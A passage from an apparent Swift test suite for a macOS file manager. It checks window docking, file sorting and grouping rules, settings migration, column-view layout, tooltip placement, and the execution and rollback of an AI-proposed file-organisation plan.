    func cloudDriveAndServerDialogsDockFlushRightToMainWindow() {
        let controller = MainWindowController()
        guard let mainWin = controller.window else {
            Issue.record("MainWindowController window should exist")
            return
        }
        defer {
            controller.currentCloudDriveWindow?.close()
            controller.currentServerWindow?.close()
            mainWin.close()
        }

        controller.openConnectCloudDrive()
        guard let cloudWin = controller.currentCloudDriveWindow?.window else {
            Issue.record("CloudDrive window should exist after openConnectCloudDrive()")
            return
        }
        let expectedCloud = MainWindowController.preferencesDockedFrame(
            mainFrame: mainWin.frame,
            dialogWidth: cloudWin.frame.width,
            visibleScreenFrame: (mainWin.screen ?? NSScreen.main)?.visibleFrame
        )
        #expect(abs(cloudWin.frame.minX - expectedCloud.minX) <= 1.0)
        #expect(abs(cloudWin.frame.maxY - mainWin.frame.maxY) <= 1.0)
        #expect(cloudWin.frame.height <= 460)

        controller.showConnectServer()
        guard let serverWin = controller.currentServerWindow?.window else {
            Issue.record("ConnectServer window should exist after showConnectServer()")
            return
        }
        let expectedServer = MainWindowController.preferencesDockedFrame(
            mainFrame: mainWin.frame,
            dialogWidth: serverWin.frame.width,
            visibleScreenFrame: (mainWin.screen ?? NSScreen.main)?.visibleFrame
        )
        #expect(abs(serverWin.frame.minX - expectedServer.minX) <= 1.0)
        #expect(abs(serverWin.frame.minY - mainWin.frame.minY) <= 1.0)
        #expect(abs(serverWin.frame.height - mainWin.frame.height) <= 1.0)
    }

    // MARK: - 排序与分组全面测试

    @Test("SortKey smart defaults and FileService sorting rules (placement, packages, tie-breakers, new keys)")
    func sortKeyDefaultsAndFileServiceSorting() {
        #expect(SortKey.name.defaultAscending == true)
        #expect(SortKey.kind.defaultAscending == true)
        #expect(SortKey.fileExtension.defaultAscending == true)
        #expect(SortKey.tag.defaultAscending == true)
        #expect(SortKey.size.defaultAscending == false)
        #expect(SortKey.sizeOnDisk.defaultAscending == false)
        #expect(SortKey.date.defaultAscending == false)
        #expect(SortKey.created.defaultAscending == false)
        #expect(SortKey.dateAdded.defaultAscending == false)

        let now = Date()
        let base = URL(fileURLWithPath: "/tmp/sort-test")
        let folderA = FileEntry(url: base.appendingPathComponent("AlphaDir"), isDirectory: true, modificationDate: now)
        let folderB = FileEntry(url: base.appendingPathComponent("BetaDir"), isDirectory: true, modificationDate: now)
        let appPkg = FileEntry(
            url: base.appendingPathComponent("Xcode.app"),
            isDirectory: true,
            isPackage: true,
            fileSize: 5000,
            modificationDate: now.addingTimeInterval(-100),
            addedDate: now.addingTimeInterval(-300),
            localizedKind: "应用程序",
            tagNames: ["开发"],
            sizeOnDisk: 4096
        )
        let docA = FileEntry(
            url: base.appendingPathComponent("a_note.txt"),
            isDirectory: false,
            fileSize: 200,
            modificationDate: now,
            addedDate: now.addingTimeInterval(-10),
            localizedKind: "文本文稿",
            tagNames: ["工作"],
            sizeOnDisk: 4096
        )
        let docB = FileEntry(
            url: base.appendingPathComponent("b_note.md"),
            isDirectory: false,
            fileSize: 200,
            modificationDate: now,
            addedDate: now.addingTimeInterval(-20),
            localizedKind: "文本文稿",
            tagNames: [],
            sizeOnDisk: 2048
        )
        let readmeNoExt = FileEntry(
            url: base.appendingPathComponent("README"),
            isDirectory: false,
            fileSize: 900,
            modificationDate: now.addingTimeInterval(-50),
            addedDate: nil,
            localizedKind: "文稿",
            tagNames: ["重要"],
            sizeOnDisk: 1024
        )
        let all = [readmeNoExt, docB, appPkg, folderB, docA, folderA]

        // 1. 大小降序 + 文件夹置顶：.app 包文件应被视为普通文件参与大小排序，且相同大小/文件夹次级保持 A→Z 升序
        let sizeDescTop = FileService.sortEntries(all, by: .size, ascending: false, folderPlacement: .top)
        #expect(sizeDescTop.map(\.name) == ["AlphaDir", "BetaDir", "Xcode.app", "README", "a_note.txt", "b_note.md"])

        // 2. 文件夹置底
        let nameAscBottom = FileService.sortEntries(all, by: .name, ascending: true, folderPlacement: .bottom)
        #expect(nameAscBottom.map(\.name) == ["a_note.txt", "b_note.md", "README", "Xcode.app", "AlphaDir", "BetaDir"])

        // 3. 文件夹与文件混合（按名称升序）
        let nameAscMixed = FileService.sortEntries(all, by: .name, ascending: true, folderPlacement: .mixed)
        #expect(nameAscMixed.map(\.name) == ["a_note.txt", "AlphaDir", "b_note.md", "BetaDir", "README", "Xcode.app"])

        // 4. 修改时间降序：相同日期的 a_note.txt 排在 b_note.md 前（不倒置次级排序）
        let dateDesc = FileService.sortEntries([docB, docA, readmeNoExt], by: .date, ascending: false, folderPlacement: .mixed)
        #expect(dateDesc.map(\.name) == ["a_note.txt", "b_note.md", "README"])

        // 5. 按类型排序：同类（文本文稿）次级按扩展名排序 (.md < .txt)
        let kindAsc = FileService.sortEntries([docA, docB], by: .kind, ascending: true, folderPlacement: .mixed)
        #expect(kindAsc.map(\.name) == ["b_note.md", "a_note.txt"])

        // 6. 按扩展名排序：无扩展名 README 始终置末
        let extAsc = FileService.sortEntries([readmeNoExt, docA, docB], by: .fileExtension, ascending: true, folderPlacement: .mixed)
        #expect(extAsc.map(\.name) == ["b_note.md", "a_note.txt", "README"])
        let extDesc = FileService.sortEntries([readmeNoExt, docA, docB], by: .fileExtension, ascending: false, folderPlacement: .mixed)
        #expect(extDesc.map(\.name) == ["a_note.txt", "b_note.md", "README"])

        // 7. 按添加时间降序：nil 置末
        let addedDesc = FileService.sortEntries([readmeNoExt, appPkg, docB, docA], by: .dateAdded, ascending: false, folderPlacement: .mixed)
        #expect(addedDesc.map(\.name) == ["a_note.txt", "b_note.md", "Xcode.app", "README"])

        // 8. 按占用空间降序
        let diskDesc = FileService.sortEntries([readmeNoExt, docB, docA, appPkg], by: .sizeOnDisk, ascending: false, folderPlacement: .mixed)
        #expect(diskDesc.map(\.name) == ["a_note.txt", "Xcode.app", "b_note.md", "README"])

        // 9. 按标签排序：无标签始终置末
        let tagAsc = FileService.sortEntries([docB, docA, readmeNoExt], by: .tag, ascending: true, folderPlacement: .mixed)
        #expect(tagAsc.map(\.name) == ["a_note.txt", "README", "b_note.md"])
    }

    @Test("FileService grouping buckets and intra-group sorting")
    func fileServiceGrouping() {
        let cal = Calendar.current
        let refDate = cal.startOfDay(for: Date()).addingTimeInterval(12 * 3600)
        let today = refDate.addingTimeInterval(-3600)
        let yesterday = refDate.addingTimeInterval(-24 * 3600)
        let lastYear = cal.date(byAdding: .year, value: -1, to: refDate) ?? refDate.addingTimeInterval(-400 * 86400)
        let base = URL(fileURLWithPath: "/tmp/group-test")

        let dir = FileEntry(url: base.appendingPathComponent("Docs"), isDirectory: true, modificationDate: today)
        let huge = FileEntry(
            url: base.appendingPathComponent("video.mov"), isDirectory: false, fileSize: 2_000_000_000, modificationDate: today, localizedKind: "影片",
            tagNames: ["媒体"])
        let small = FileEntry(
            url: base.appendingPathComponent("notes.txt"), isDirectory: false, fileSize: 512, modificationDate: yesterday, localizedKind: "文本文稿", tagNames: [])
        let oldNoExt = FileEntry(
            url: base.appendingPathComponent("Makefile"), isDirectory: false, fileSize: 0, modificationDate: lastYear, localizedKind: "文稿", tagNames: ["构建"])

        let all = [small, oldNoExt, huge, dir]

        let folderGroupTitle = GotooL10n.text("fileService.group.folder", defaultValue: "Folders")
        let byKindTop = FileService.groupEntries(all, by: .kind, sortKey: .name, ascending: true, folderPlacement: .top, referenceDate: refDate)
        #expect(byKindTop.first?.title == folderGroupTitle)
        #expect(byKindTop.map(\.title).contains("影片"))

        let byKindBottom = FileService.groupEntries(all, by: .kind, sortKey: .name, ascending: true, folderPlacement: .bottom, referenceDate: refDate)
        #expect(byKindBottom.last?.title == folderGroupTitle)

        let byExt = FileService.groupEntries(all, by: .fileExtension, sortKey: .name, ascending: true, folderPlacement: .top, referenceDate: refDate)
        #expect(byExt.map(\.title) == [folderGroupTitle, ".MOV", ".TXT", GotooL10n.text("fileService.group.noExtension", defaultValue: "No Extension")])

        let byDate = FileService.groupEntries(all, by: .date, sortKey: .date, ascending: false, folderPlacement: .top, referenceDate: refDate)
        #expect(
            byDate.map(\.title) == [
                GotooL10n.text("fileService.group.date.today", defaultValue: "Today"),
                GotooL10n.text("fileService.group.date.yesterday", defaultValue: "Yesterday"),
                GotooL10n.text("fileService.group.date.lastYear", defaultValue: "Last Year"),
            ]
        )
        #expect(byDate.first?.entries.map(\.name) == ["Docs", "video.mov"])

        let bySize = FileService.groupEntries(all, by: .size, sortKey: .size, ascending: false, folderPlacement: .top, referenceDate: refDate)
        #expect(
            bySize.map(\.title) == [
                folderGroupTitle,
                GotooL10n.text("fileService.group.size.huge", defaultValue: "Huge (> 1 GB)"),
                GotooL10n.text("fileService.group.size.small", defaultValue: "Small (< 1 MB)"),
                GotooL10n.text("fileService.group.size.empty", defaultValue: "Empty (0 bytes)"),
            ]
        )

        let byTag = FileService.groupEntries(all, by: .tag, sortKey: .name, ascending: true, folderPlacement: .top, referenceDate: refDate)
        #expect(byTag.last?.title == GotooL10n.text("fileService.group.noTag", defaultValue: "No Tag"))
        #expect(byTag.count == 3)
    }

    @Test("UserSettings legacy foldersOnTop migration and per-folder sort preferences")
    func userSettingsSortMigrationAndPerFolderMemory() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let legacyJSON = """
            {
                "foldersOnTop": false,
                "showHiddenFiles": true
            }
            """
        let decoded = try JSONDecoder().decode(UserSettings.self, from: Data(legacyJSON.utf8))
        #expect(decoded.folderPlacement == .mixed)
        #expect(decoded.foldersOnTop == false)
        #expect(decoded.defaultSortKey == .dateAdded)
        #expect(decoded.defaultSortAscending == false)
        #expect(decoded.defaultGroupBy == .dateAdded)
        #expect(decoded.rememberFolderSort == true)

        var settings = UserSettings()
        settings.defaultSortKey = .name
        settings.defaultSortAscending = true
        settings.defaultGroupBy = .none
        settings.folderPlacement = .bottom

        let downloads = dir.appendingPathComponent("Downloads", isDirectory: true)
        let customPref = FolderSortPreference(sortKey: .dateAdded, sortAscending: false, groupBy: .dateAdded)
        settings.setFolderSortPreference(customPref, for: downloads)
        #expect(settings.hasCustomSortPreference(for: downloads))
        #expect(settings.resolvedSortPreference(for: downloads) == customPref)

        let settingsURL = dir.appendingPathComponent("settings.json")
        #expect(SettingsStore.save(settings, to: settingsURL))
        let reloaded = SettingsStore.load(from: settingsURL)
        #expect(reloaded.folderPlacement == .bottom)
        #expect(reloaded.resolvedSortPreference(for: downloads) == customPref)

        var mutable = reloaded
        mutable.rememberFolderSort = false
        #expect(mutable.resolvedSortPreference(for: downloads) == mutable.defaultSortPreference)
        mutable.clearFolderSortPreference(for: downloads)
        #expect(!mutable.hasCustomSortPreference(for: downloads))
    }

    @MainActor
    @Test("FileListView, FileIconsView grouping and FileColumnsView sort propagation")
    func viewsGroupingAndColumnsSortPropagation() async throws {
        _ = NSApplication.shared
        let dir = try makeTempDir()
        let sub = dir.appendingPathComponent("SubFolder")
        let fileSmall = sub.appendingPathComponent("a.txt")
        let fileBig = sub.appendingPathComponent("b.txt")
        defer { try? FileManager.default.removeItem(at: dir) }

        try FileManager.default.createDirectory(at: sub, withIntermediateDirectories: true)
        try Data("1".utf8).write(to: fileSmall)
        try Data(repeating: 65, count: 400).write(to: fileBig)
        let rootFile = dir.appendingPathComponent("readme.md")
        try Data("hello".utf8).write(to: rootFile)

        let entries = FileService.loadEntries(at: dir)

        let folderGroupTitle = GotooL10n.text("fileService.group.folder", defaultValue: "Folders")
        // 1. FileListView 分组与选择跳过分组头
        let listView = FileListView(frame: NSRect(x: 0, y: 0, width: 620, height: 320))
        listView.setEntries(entries, sortKey: .name, ascending: true, groupBy: .kind, folderPlacement: .top)
        #expect(listView.visibleGroupTitles.contains(folderGroupTitle))
        listView.selectAllEntries()
        #expect(listView.selectedEntries.count == entries.count)
        listView.deselectAllEntries()
        listView.selectURLs([rootFile])
        #expect(listView.selectedEntries.map(\.name) == ["readme.md"])
        listView.invertSelection()
        #expect(listView.selectedEntries.map(\.name) == ["SubFolder"])

        // 2. FileIconsView 分组
        let iconsView = FileIconsView(frame: NSRect(x: 0, y: 0, width: 620, height: 320))
        iconsView.setEntries(entries, sortKey: .name, ascending: true, groupBy: .fileExtension, folderPlacement: .top)
        #expect(iconsView.visibleGroupTitles == [folderGroupTitle, ".MD"])
        iconsView.selectAllEntries()
        #expect(iconsView.selectedEntries.count == entries.count)

        // 3. FileColumnsView 子栏继承排序并支持 live 重排
        let colView = FileColumnsView(frame: NSRect(x: 0, y: 0, width: 620, height: 320))
        colView.setEntries(entries, sortKey: .size, ascending: false, folderPlacement: .top)
        colView.selectURLs([sub])
        await colView.waitForPendingColumnLoads()
        colView.reloadColumn(at: 1, directory: sub, selecting: fileBig)
        await colView.waitForPendingColumnLoads()
        #expect(colView.selectedEntries.first?.name == "b.txt")
    }

    @MainActor
    @Test("Group header title label allocates full cellSize width without clipping Adobe PDF (.pdf)")
    func groupHeaderTitleDoesNotClip() {
        _ = NSApplication.shared
        let win = NSWindow(
            contentRect: NSRect(x: 0, y: 0, width: 680, height: 320),
            styleMask: [.titled],
            backing: .buffered,
            defer: false
        )
        win.isReleasedWhenClosed = false
        let listView = FileListView(frame: NSRect(x: 0, y: 0, width: 680, height: 320))
        win.contentView?.addSubview(listView)

        let pdfEntry = FileEntry(
            url: URL(fileURLWithPath: "/tmp/sample.pdf"),
            isDirectory: false,
            fileSize: 1024,
            localizedKind: "Adobe PDF (.pdf)"
        )
        listView.setEntries([pdfEntry], sortKey: .name, ascending: true, groupBy: .kind, folderPlacement: .top)
        win.layoutIfNeeded()
        listView.layoutSubtreeIfNeeded()

        func findTable(in view: NSView) -> NSTableView? {
            if let tv = view as? NSTableView { return tv }
            for sub in view.subviews {
                if let found = findTable(in: sub) { return found }
            }
            return nil
        }

        func findTextFields(in view: NSView) -> [NSTextField] {
            var res: [NSTextField] = []
            if let tf = view as? NSTextField { res.append(tf) }
            for sub in view.subviews {
                res.append(contentsOf: findTextFields(in: sub))
            }
            return res
        }

        guard let table = findTable(in: listView) else {
            Issue.record("Expected NSTableView inside FileListView")
            return
        }
        table.reloadData()
        table.layoutSubtreeIfNeeded()
        guard let headerCell = table.view(atColumn: 0, row: 0, makeIfNecessary: true) else {
            Issue.record("Expected group header cell at row 0")
            return
        }
        headerCell.layoutSubtreeIfNeeded()
        let fields = findTextFields(in: headerCell)
        guard let titleField = fields.first(where: { $0.stringValue == "Adobe PDF (.pdf)" }) else {
            Issue.record("Expected group title label with 'Adobe PDF (.pdf)'")
            return
        }
        let neededW = titleField.cell?.cellSize(forBounds: NSRect(x: 0, y: 0, width: 10_000, height: 24)).width ?? 0
        #expect(titleField.frame.width >= ceil(neededW))
        win.close()
    }

    @MainActor
    @Test("AppState.applyGlobalSortDefaults syncs global sort and group settings to open panes")
    func appStateGlobalSortDefaultsSyncToOpenPanes() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }
        let folderA = dir.appendingPathComponent("A", isDirectory: true)
        let folderB = dir.appendingPathComponent("B", isDirectory: true)
        try FileManager.default.createDirectory(at: folderA, withIntermediateDirectories: true)
        try FileManager.default.createDirectory(at: folderB, withIntermediateDirectories: true)

        let settingsURL = dir.appendingPathComponent("settings.json")
        let appState = AppState(settingsURL: settingsURL, monitorVolumes: false)
        let tab = appState.addTab(url: folderA, layout: .vertical)
        let paneAID = tab.panes[0].id
        let paneBID = tab.panes[1].id
        appState.updatePane(id: paneBID) { $0.currentURL = folderB }
        appState.updateSettings {
            $0.rememberFolderSort = true
            $0.setFolderSortPreference(FolderSortPreference(sortKey: .name, sortAscending: true, groupBy: .none), for: folderA)
            $0.defaultSortKey = .date
            $0.defaultSortAscending = false
            $0.defaultGroupBy = .kind
        }

        appState.applyGlobalSortDefaults(applyToActivePane: true)

        let updatedA = appState.activeTab?.panes.first(where: { $0.id == paneAID })
        let updatedB = appState.activeTab?.panes.first(where: { $0.id == paneBID })
        #expect(updatedA?.sortKey == .date)
        #expect(updatedA?.sortAscending == false)
        #expect(updatedA?.groupBy == .kind)
        #expect(!appState.settings.hasCustomSortPreference(for: folderA))
        #expect(updatedB?.sortKey == .date)
        #expect(updatedB?.groupBy == .kind)
    }

    @MainActor
    @Test("FileColumnsView syncs sort/group to child columns and expands width for long filenames")
    func columnsViewGlobalSyncGroupingAndFullFilenameWidth() async throws {
        _ = NSApplication.shared
        let dir = try makeTempDir()
        let sub = dir.appendingPathComponent("FolderA", isDirectory: true)
        let longRootName = "root_extremely_long_document_name_to_verify_columns_expand_width_完整显示测试.txt"
        let longChildName = "zebra_very_long_filename_for_columns_expansion_check_中文完整文件名展开测试.pdf"
        let midChildName = "alpha.txt"
        let smallChildName = "small.txt"
        defer { try? FileManager.default.removeItem(at: dir) }

        try FileManager.default.createDirectory(at: sub, withIntermediateDirectories: true)
        try Data("root".utf8).write(to: dir.appendingPathComponent(longRootName))
        try Data(repeating: 65, count: 500).write(to: sub.appendingPathComponent(longChildName))
        try Data(repeating: 66, count: 200).write(to: sub.appendingPathComponent(midChildName))
        try Data("1".utf8).write(to: sub.appendingPathComponent(smallChildName))

        let colView = FileColumnsView(frame: NSRect(x: 0, y: 0, width: 900, height: 320))
        let rootEntries = FileService.loadEntries(at: dir, sortKey: .name, ascending: true, folderPlacement: .top)
        colView.setEntries(rootEntries, sortKey: .name, ascending: true, groupBy: .none, folderPlacement: .top)
        colView.layoutSubtreeIfNeeded()

        let expectedMinRootTextW = ceil((longRootName as NSString).size(withAttributes: [.font: DesignTokens.fontMedium(12.5)]).width)
        #expect((colView.columnWidths.first ?? 0) > 230)
        #expect((colView.columnWidths.first ?? 0) >= expectedMinRootTextW + 40)

        colView.selectURLs([sub])
        await colView.waitForPendingColumnLoads()
        colView.layoutSubtreeIfNeeded()
        #expect(colView.columnWidths.count == 2)
        #expect((colView.columnWidths[safe: 1] ?? 0) > 230)

        // 切换为全局：大小降序 + 按类型分组 + 文件夹置底
        let resortedRoot = FileService.sortEntries(rootEntries, by: .size, ascending: false, folderPlacement: .bottom)
        colView.setEntries(resortedRoot, sortKey: .size, ascending: false, groupBy: .kind, folderPlacement: .bottom)
        colView.layoutSubtreeIfNeeded()

        #expect(colView.columnGroupTitles.first?.last == GotooL10n.text("fileService.group.folder", defaultValue: "Folders"))
        #expect(!(colView.columnGroupTitles[safe: 1] ?? []).isEmpty)
        #expect(colView.columnEntryNames[safe: 1] == [longChildName, midChildName, smallChildName])
    }

    @MainActor
    @Test("FileColumnsView appends inline preview column for single file, expands >960pt for ultra-long filenames, and scrolls horizontally")
    func columnsViewAppendsInlinePreviewAndScrollsHorizontally() throws {
        _ = NSApplication.shared
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let ultraLongName =
            "This Champions Guide will focus on the Workshop experience and will offer exercises simple facilitation techniques and a high-level outline of a workshop that you can follow to guide your team..pdf"
        let fileURL = dir.appendingPathComponent(ultraLongName)
        try Data("pdf".utf8).write(to: fileURL)

        let colView = FileColumnsView(frame: NSRect(x: 0, y: 0, width: 640, height: 320))
        colView.disableLiveQuickLookView = true
        let entries = FileService.loadEntries(at: dir)
        colView.setEntries(entries, sortKey: .name, ascending: true, groupBy: .none, folderPlacement: .top)
        colView.layoutSubtreeIfNeeded()

        let textW = ceil((ultraLongName as NSString).size(withAttributes: [.font: DesignTokens.fontMedium(12.5)]).width)
        #expect((colView.columnWidths.first ?? 0) > 960)
        #expect((colView.columnWidths.first ?? 0) >= textW + 40)
        #expect(colView.horizontalContentWidth > colView.frame.width)

        // 选中普通文件后在末列追加内联预览卡片
        colView.selectURLs([fileURL])
        colView.layoutSubtreeIfNeeded()
        #expect(colView.isPreviewColumnVisible == true)
        #expect(colView.displayedColumnContainerSubviewCount == 2)
        #expect(colView.selectedEntries.first?.name == ultraLongName)
        #expect(colView.previewColumnForTesting?.displayedFilenameForTesting == ultraLongName)

        // 验证可自由横向左右滚动及边界夹紧
        colView.scrollHorizontally(to: 240)
        #expect(abs(colView.horizontalScrollOffset - 240) <= 1.0)
        colView.scrollHorizontally(to: 0)
        #expect(abs(colView.horizontalScrollOffset) <= 1.0)
        colView.scrollHorizontally(to: 99999)
        #expect(colView.horizontalScrollOffset > 240)
        #expect(colView.horizontalScrollOffset <= colView.horizontalContentWidth - colView.frame.width + 20)
    }

    @MainActor
    @Test("GhostDiffWindowController uses unified cardless chrome and toggles conflict-only filter button")
    func ghostDiffWindowChromeAndConflictToggle() throws {
        _ = NSApplication.shared

        func containsLegacyControl(in root: NSView?) -> Bool {
            guard let root else { return false }
            if root is NSSegmentedControl || root is NSSearchField || root is NSPopUpButton {
                return true
            }
            if let btn = root as? NSButton,
                !(btn is GotooPillButton),
                btn.bezelStyle == .push || btn.bezelStyle == .accessoryBar
            {
                return true
            }
            return root.subviews.contains(where: { containsLegacyControl(in: $0) })
        }

        let dir = URL(fileURLWithPath: "/tmp/ghost-diff-ui-test", isDirectory: true)
        let targetDir = dir.appendingPathComponent("Archives", isDirectory: true)
        let cleanOps = [
            AIFileOperation(kind: .createDirectory, destinationURL: targetDir, rationale: "物化语义簇目标目录", confidence: 0.96),
            AIFileOperation(
                kind: .move, sourceURL: dir.appendingPathComponent("ArchiveTool.dmg"), destinationURL: targetDir.appendingPathComponent("ArchiveTool.dmg"),
                rationale: "移入 Archives", confidence: 0.92),
        ]
        let cleanPlan = AIActionPlan(
            origin: .spatialMaterialize,
            title: "物化语义簇：压缩包与安装包",
            summary: "拟在 Downloads 创建「Archives」并归入 1 项",
            providerName: "Gotoo 空间语义引擎",
            operations: cleanOps
        )
        let cleanCtrl = GhostDiffWindowController(plan: cleanPlan)
        #expect(cleanCtrl.window?.titlebarAppearsTransparent == true)
        #expect(cleanCtrl.window?.styleMask.contains(.fullSizeContentView) == true)
        #expect(!containsLegacyControl(in: cleanCtrl.window?.contentView))
        #expect(cleanCtrl.isSafeOnlyButtonHidden == true)

        let conflictOps = [
            AIFileOperation(
                kind: .move,
                sourceURL: dir.appendingPathComponent("ArchiveTool.dmg"),
                destinationURL: targetDir.appendingPathComponent("ArchiveTool.dmg"),
                rationale: "移入 Archives",
                confidence: 0.92,
                hasConflict: true,
                isApproved: false
            )
        ]
        let conflictPlan = AIActionPlan(
            origin: .spatialMaterialize,
            title: "物化语义簇：冲突测试",
            summary: "存在 1 项冲突",
            providerName: "Gotoo 空间语义引擎",
            operations: conflictOps
        )
        let conflictCtrl = GhostDiffWindowController(plan: conflictPlan)
        #expect(!containsLegacyControl(in: conflictCtrl.window?.contentView))
        #expect(conflictCtrl.isSafeOnlyButtonHidden == false)
    }

    @Test("SemanticCluster generates concise short recognition tags and distinguishes standard color tags")
    func semanticClusterShortTagsAndColorDetection() {
        let installers = SemanticCluster(
            id: "archives",
            title: "安装包",
            subtitle: "2 项",
            symbolName: "shippingbox",
            suggestedFolderName: "Archives",
            urls: [
                URL(fileURLWithPath: "/tmp/ArchiveTool.dmg"),
                URL(fileURLWithPath: "/tmp/Helper.pkg"),
            ],
            totalBytes: 100
        )
        #expect(installers.suggestedShortTag == "软件")

        let zips = SemanticCluster(
            id: "archives",
            title: "压缩包",
            subtitle: "2 项",
            symbolName: "doc.zipper",
            suggestedFolderName: "Archives",
            urls: [
                URL(fileURLWithPath: "/tmp/backup.zip"),
                URL(fileURLWithPath: "/tmp/data.tar.gz"),
            ],
            totalBytes: 100
        )
        #expect(zips.suggestedShortTag == "压缩")

        let design = SemanticCluster(
            id: "design",
            title: "图像与设计",
            subtitle: "1 项",
            symbolName: "photo",
            suggestedFolderName: "Design",
            urls: [URL(fileURLWithPath: "/tmp/banner.png")],
            totalBytes: 50
        )
        #expect(design.suggestedShortTag == "图片")

        let audioOnly = SemanticCluster(
            id: "media",
            title: "媒体资源",
            subtitle: "1 项",
            symbolName: "music.note",
            suggestedFolderName: "Media",
            urls: [URL(fileURLWithPath: "/tmp/track.mp3")],
            totalBytes: 50
        )
        #expect(audioOnly.suggestedShortTag == "音频")

        #expect(FileService.isStandardColorOnlyTag("红色") == true)
        #expect(FileService.isStandardColorOnlyTag("Blue") == true)
        #expect(FileService.isStandardColorOnlyTag("软件") == false)
        #expect(FileService.isStandardColorOnlyTag("图片") == false)
    }

    @MainActor
    @Test("Materialize cluster plan attaches short tag, survives PrivacyGuard, executes and rolls back cleanly")
    func materializeClusterAutoTagsAndRollback() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let dmgURL = dir.appendingPathComponent("ArchiveTool.dmg")
        let pkgURL = dir.appendingPathComponent("Tool.pkg")
        try Data("dmg".utf8).write(to: dmgURL)
        try Data("pkg".utf8).write(to: pkgURL)

        let cluster = SemanticCluster(
            id: "archives",
            title: "压缩包与安装包",
            subtitle: "2 个安装包",
            symbolName: "shippingbox",
            suggestedFolderName: "Archives",
            urls: [dmgURL, pkgURL],
            totalBytes: 6
        )

        let plan = MainWindowController.buildMaterializePlan(for: cluster, in: dir)
        #expect(plan.summary.contains("标签：软件"))
        #expect(plan.operations.contains(where: { $0.kind == .createDirectory && $0.destinationURL?.lastPathComponent == "Archives" }))
        #expect(
            plan.operations.contains(where: {
                $0.kind == .updateFinderTags && $0.sourceURL?.lastPathComponent == "Archives" && $0.commentOrTags == ["软件"]
            }))

        let validated = PrivacyGuard.validatePlan(plan)
        #expect(validated.operations.count == plan.operations.count)
        #expect(validated.operations.contains(where: { $0.kind == .updateFinderTags && $0.commentOrTags == ["软件"] }))

        let db = try SQLiteDatabase(url: dir.appendingPathComponent("materialize.sqlite"))
        let journal = TransactionJournal(database: db)
        let report = AIPlanExecutor.execute(plan: validated, journal: journal)
        #expect(report.errors.isEmpty)
        #expect(report.succeededCount == 4)

        let targetDir = dir.appendingPathComponent("Archives", isDirectory: true)
        #expect(FileManager.default.fileExists(atPath: targetDir.path))
        let tags = (try? targetDir.resourceValues(forKeys: [.tagNamesKey]).tagNames) ?? []
        #expect(tags.contains("软件"))
        #expect(FileManager.default.fileExists(atPath: targetDir.appendingPathComponent("ArchiveTool.dmg").path))

        guard let txID = report.transactionID else {
            Issue.record("Missing transaction ID")
            return
        }
        if case .failure(let err) = journal.rollback(transactionID: txID) {
            Issue.record("Rollback failed: \(err.message)")
        }
        #expect(FileManager.default.fileExists(atPath: dmgURL.path))
        #expect(FileManager.default.fileExists(atPath: pkgURL.path))
        #expect(!FileManager.default.fileExists(atPath: targetDir.path))
    }

    @MainActor
    @Test("GotooTooltipController preserves and renders shortcut badges, flips near screen edges, and attaches to buttons")
    func gotooTooltipControllerNameNormalizationPlacementAndLifecycle() {
        _ = NSApplication.shared

        // 1. 保留操作名称与快捷键指令（兼容空格/keycap 解析），非快捷键括号描述保持原样
        #expect(GotooTooltipController.displayButtonName(from: "后退 (⌘[)") == "后退 ⌘[")
        #expect(GotooTooltipController.displayButtonName(from: "列表视图 (⌘1)") == "列表视图 ⌘1")
        #expect(GotooTooltipController.displayButtonName(from: "快速查看 (Space)") == "快速查看 Space")
        #expect(GotooTooltipController.displayButtonName(from: "切换显示隐藏文件 (⇧⌘.)") == "切换显示隐藏文件 ⇧⌘.")
        #expect(GotooTooltipController.displayButtonName(from: "下载并预览 (≤ 8 MB)") == "下载并预览 (≤ 8 MB)")
        #expect(GotooTooltipController.displayButtonName(from: "排序方式：名称 ↑") == "排序方式：名称 ↑")
        #expect(GotooTooltipController.displayButtonName(from: "导出备份 (.json)…") == "导出备份 (.json)…")
        #expect(GotooTooltipController.displayButtonName(from: "   ") == "")
        let parsed = GotooTooltipController.parseTooltipLine("后退 (⌘[)")
        #expect(parsed.label == "后退" && parsed.shortcut == "⌘[")
        let nonShortcut = GotooTooltipController.parseTooltipLine("下载并预览 (≤ 8 MB)")
        #expect(nonShortcut.label == "下载并预览 (≤ 8 MB)" && nonShortcut.shortcut == nil)

        // 2. 屏幕位置布局：默认置底居中，贴近底部时自动翻转到上方，贴近左右边缘时夹紧
        let screen = NSRect(x: 0, y: 0, width: 1440, height: 900)
        let size = NSSize(width: 80, height: 24)
        let normalAnchor = NSRect(x: 700, y: 500, width: 26, height: 26)
        let normalFrame = GotooTooltipController.computedPanelFrame(
            panelSize: size,
            anchorScreenRect: normalAnchor,
            visibleScreenFrame: screen
        )
        #expect(normalFrame.maxY <= normalAnchor.minY)
        #expect(abs(normalFrame.midX - normalAnchor.midX) <= 1)

        let bottomAnchor = NSRect(x: 700, y: 8, width: 26, height: 20)
        let flippedFrame = GotooTooltipController.computedPanelFrame(
            panelSize: size,
            anchorScreenRect: bottomAnchor,
            visibleScreenFrame: screen
        )
        #expect(flippedFrame.minY >= bottomAnchor.maxY)

        let leftAnchor = NSRect(x: 2, y: 500, width: 20, height: 24)
        let clampedLeft = GotooTooltipController.computedPanelFrame(
            panelSize: size,
            anchorScreenRect: leftAnchor,
            visibleScreenFrame: screen
        )
        #expect(clampedLeft.minX >= screen.minX + 8)

        let rightAnchor = NSRect(x: 1425, y: 500, width: 20, height: 24)
        let clampedRight = GotooTooltipController.computedPanelFrame(
            panelSize: size,
            anchorScreenRect: rightAnchor,
            visibleScreenFrame: screen
        )
        #expect(clampedRight.maxX <= screen.maxX - 8)

        // 2b. 带指示喙几何定位与阴影内边距扩展
        let normalPlacement = GotooTooltipController.computedPlacement(
            pillWidth: 80,
            anchorScreenRect: normalAnchor,
            visibleScreenFrame: screen
        )
        #expect(normalPlacement.beakEdge == .top)
        #expect(normalPlacement.panelFrame.width == 104.0)
        #expect(normalPlacement.panelFrame.height == normalPlacement.visualFrame.height + 22)
        #expect(abs((normalPlacement.panelFrame.minX + normalPlacement.beakCenterXInPanel) - normalAnchor.midX) <= 1)

        let bottomPlacement = GotooTooltipController.computedPlacement(
            pillWidth: 80,
            anchorScreenRect: bottomAnchor,
            visibleScreenFrame: screen
        )
        #expect(bottomPlacement.beakEdge == .bottom)

        let leftPlacement = GotooTooltipController.computedPlacement(
